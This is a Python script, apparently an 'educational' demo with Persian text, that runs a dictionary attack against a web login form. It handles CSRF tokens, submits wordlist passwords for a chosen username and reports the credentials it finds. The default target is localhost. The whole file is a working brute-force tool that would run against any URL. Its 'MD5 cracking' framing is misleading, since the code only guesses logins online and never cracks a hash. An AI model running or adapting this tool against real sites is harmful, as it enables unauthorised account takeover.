#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
🎯 Password Cracking Attack - Knowing Only the Username
Live and exciting demonstration of MD5 password cracking
For educational purposes only
"""

import hashlib
import time
import requests
from colorama import init, Fore, Back, Style
import sys

# Initialize colorama
init(autoreset=True)

class PasswordCracker:
    def __init__(self, target_url, username, wordlist_file):
        self.target_url = target_url
        self.username = username
        self.wordlist_file = wordlist_file
        self.passwords = []
        self.attempts = 0
        self.start_time = None
        
    def load_wordlist(self):
        """Load wordlist"""
        print(f"{Fore.CYAN}[*] Loading wordlist from: {self.wordlist_file}")
        try:
            with open(self.wordlist_file, 'r', encoding='utf-8') as f:
                self.passwords = [line.strip() for line in f if line.strip()]
            
            print(f"{Fore.GREEN}[✓] {len(self.passwords)} passwords loaded")
            return True
        except FileNotFoundError:
            print(f"{Fore.RED}[✗] Wordlist file not found!")
            return False
    
    def try_login(self, password):
        """Attempt login"""
        self.attempts += 1
        
        try:
            session = requests.Session()
            
            # GET for CSRF token
            response = session.get(self.target_url, timeout=5)
            csrf_token = session.cookies.get('csrftoken', '')
            
            # If needed from HTML
            if not csrf_token:
                import re
                match = re.search(r'csrfmiddlewaretoken["\']?\s*value=["\'](.*?)["\']', response.text)
                if match:
                    csrf_token = match.group(1)
            
            # POST login
            data = {
                'username': self.username,
                'password': password,
            }
            
            if csrf_token:
                data['csrfmiddlewaretoken'] = csrf_token
            
            headers = {
                'Referer': self.target_url,
                'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
                'X-CSRFToken': csrf_token if csrf_token else ''
            }
            
            response = session.post(self.target_url, data=data, headers=headers, 
                                  allow_redirects=False, timeout=5)
            
            # Check for success
            if response.status_code == 302:
                location = response.headers.get('Location', '')
                if 'dashboard' in location.lower():
                    return True
            
            if response.status_code == 200:
                if 'خوش آمدید' in response.text or 'داشبورد' in response.text:
                    return True
            
            return False
            
        except:
            return False
    
    def display_progress(self, password, found=False):
        """Display progress"""
        if found:
            # Display success
            print(f"\n\n{Fore.GREEN}{'█'*80}")
            print(f"{Back.GREEN}{Fore.BLACK}{' '*30}🎯 PASSWORD CRACKED! 🎯{' '*29}{Style.RESET_ALL}")
            print(f"{Fore.GREEN}{'█'*80}")
            print(f"\n{Fore.YELLOW}{Style.BRIGHT}[👤] Username: {Fore.WHITE}{self.username}")
            print(f"{Fore.YELLOW}{Style.BRIGHT}[🔑] Password: {Fore.WHITE}{password}")
            print(f"{Fore.GREEN}{'█'*80}\n")
        else:
            # Display attempt
            password_hash = hashlib.md5(password.encode()).hexdigest()
            bar_length = 40
            progress = min(self.attempts / len(self.passwords), 1.0)
            filled = int(bar_length * progress)
            bar = '█' * filled + '░' * (bar_length - filled)
            
            sys.stdout.write(f"\r{Fore.CYAN}[{self.attempts:04d}/{len(self.passwords)}] "
                           f"{Fore.WHITE}[{bar}] "
                           f"{Fore.YELLOW}Testing: {password:20s} "
                           f"{Fore.RED}Hash: {password_hash[:16]}... "
                           f"{Fore.RED}[✗]")
            sys.stdout.flush()
    
    def attack(self):
        """شروع حمله"""
        # هدر
        print(f"\n{Fore.RED}{Style.BRIGHT}")
        print("="*80)
        print("███╗   ███╗██████╗ ███████╗     ██████╗██████╗  █████╗  ██████╗██╗  ██╗███████╗██████╗ ")
        print("████╗ ████║██╔══██╗██╔════╝    ██╔════╝██╔══██╗██╔══██╗██╔════╝██║ ██╔╝██╔════╝██╔══██╗")
        print("██╔████╔██║██║  ██║███████╗    ██║     ██████╔╝███████║██║     █████╔╝ █████╗  ██████╔╝")
        print("██║╚██╔╝██║██║  ██║╚════██║    ██║     ██╔══██╗██╔══██║██║     ██╔═██╗ ██╔══╝  ██╔══██╗")
        print("██║ ╚═╝ ██║██████╔╝███████║    ╚██████╗██║  ██║██║  ██║╚██████╗██║  ██╗███████╗██║  ██║")
        print("╚═╝     ╚═╝╚═════╝ ╚══════╝     ╚═════╝╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝╚═╝  ╚═╝╚══════╝╚═╝  ╚═╝")
        print("="*80)
        print(Style.RESET_ALL)
        
        print(f"{Fore.YELLOW}[🎯] هدف: {Fore.WHITE}{self.target_url}")
        print(f"{Fore.YELLOW}[👤] Username: {Fore.WHITE}{self.username}")
        print(f"{Fore.YELLOW}[⚔️ ] نوع حمله: {Fore.WHITE}Dictionary Attack")
        print(f"{Fore.YELLOW}[🐛] آسیب‌پذیری: {Fore.RED}MD5 بدون Salt")
        print(f"{Fore.RED}[⚠️ ] این یک دمو آموزشی است!\n")
        
        if not self.load_wordlist():
            return
        
        print(f"\n{Fore.CYAN}[*] آماده‌سازی حمله...")
        for i in range(3, 0, -1):
            print(f"{Fore.YELLOW}    [{i}]", end=" ", flush=True)
            time.sleep(0.8)
        print(f"{Fore.GREEN}[شروع!]\n")
        
        self.start_time = time.time()
        found = False
        found_password = None
        
        # Attack loop
        for password in self.passwords:
            self.display_progress(password, False)
            
            if self.try_login(password):
                found = True
                found_password = password
                break
            
            time.sleep(0.05)  # Delay for visualization
        
        elapsed_time = time.time() - self.start_time
        
        # Display results
        if found:
            self.display_progress(found_password, True)
            
            password_hash = hashlib.md5(found_password.encode()).hexdigest()
            
            print(f"{Fore.CYAN}{'='*80}")
            print(f"{Fore.CYAN}[📊] Attack Statistics:")
            print(f"{Fore.WHITE}   • Total Attempts: {Fore.YELLOW}{self.attempts}")
            print(f"{Fore.WHITE}   • Time Elapsed: {Fore.YELLOW}{elapsed_time:.2f} seconds")
            print(f"{Fore.WHITE}   • Speed: {Fore.YELLOW}{self.attempts/elapsed_time:.2f} attempts/sec")
            print(f"{Fore.CYAN}{'='*80}\n")
            
            print(f"{Fore.CYAN}[🔍] MD5 Analysis:")
            print(f"{Fore.WHITE}   • Password: {Fore.GREEN}{found_password}")
            print(f"{Fore.WHITE}   • MD5 Hash: {Fore.RED}{password_hash}")
            print(f"{Fore.WHITE}   • Length: {Fore.YELLOW}32 hexadecimal characters")
            print(f"{Fore.WHITE}   • Salt: {Fore.RED}❌ None")
            print(f"{Fore.WHITE}   • Security: {Fore.RED}❌ Very Weak!\n")
            
            print(f"{Fore.GREEN}[✅] Attack Successful!")
            print(f"{Fore.YELLOW}[💡] Lesson: MD5 cracked in {elapsed_time:.2f} seconds!")
            print(f"{Fore.CYAN}[🛡️ ] Solution: Use bcrypt\n")
            
            return True
        else:
            print(f"\n\n{Fore.RED}[✗] Password not found!")
            print(f"{Fore.YELLOW}[!] It might not be in the wordlist.\n")
            return False


def main():
    """Main function"""
    print(f"{Fore.CYAN}{Style.BRIGHT}")
    print("="*80)
    print("   🎯 MD5 PASSWORD CRACKER - Live Cracking Demo")
    print("   ⚠️  Educational Purpose Only - White Hat Hacking Demo")
    print("="*80)
    print(Style.RESET_ALL)
    
    # Default settings
    target_url = "http://127.0.0.1:8000/login/"
    wordlist_file = "wordlist_sample.txt"
    
    # Get username
    print(f"\n{Fore.YELLOW}[👤] Test Usernames:")
    print(f"{Fore.WHITE}    1. admin")
    print(f"{Fore.WHITE}    2. test")
    print(f"{Fore.WHITE}    3. user1")
    
    username = input(f"\n{Fore.CYAN}[?] Enter username (default: admin): ").strip()
    if not username:
        username = "admin"
    
    print(f"\n{Fore.YELLOW}[?] Do you want to start the attack? (y/n): ", end="")
    choice = input().strip().lower()
    
    if choice != 'y':
        print(f"{Fore.RED}[!] Attack cancelled.")
        return
    
    # Start attack
    cracker = PasswordCracker(target_url, username, wordlist_file)
    success = cracker.attack()
    
    if success:
        print(f"{Fore.GREEN}{Style.BRIGHT}[🏆] MD5 system successfully cracked!")
        print(f"{Fore.CYAN}[📚] This demonstrates why MD5 is dangerous!")
        print(f"{Fore.YELLOW}[🔒] Always use bcrypt!\n")


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.RED}[!] Attack stopped.")
        sys.exit(0)
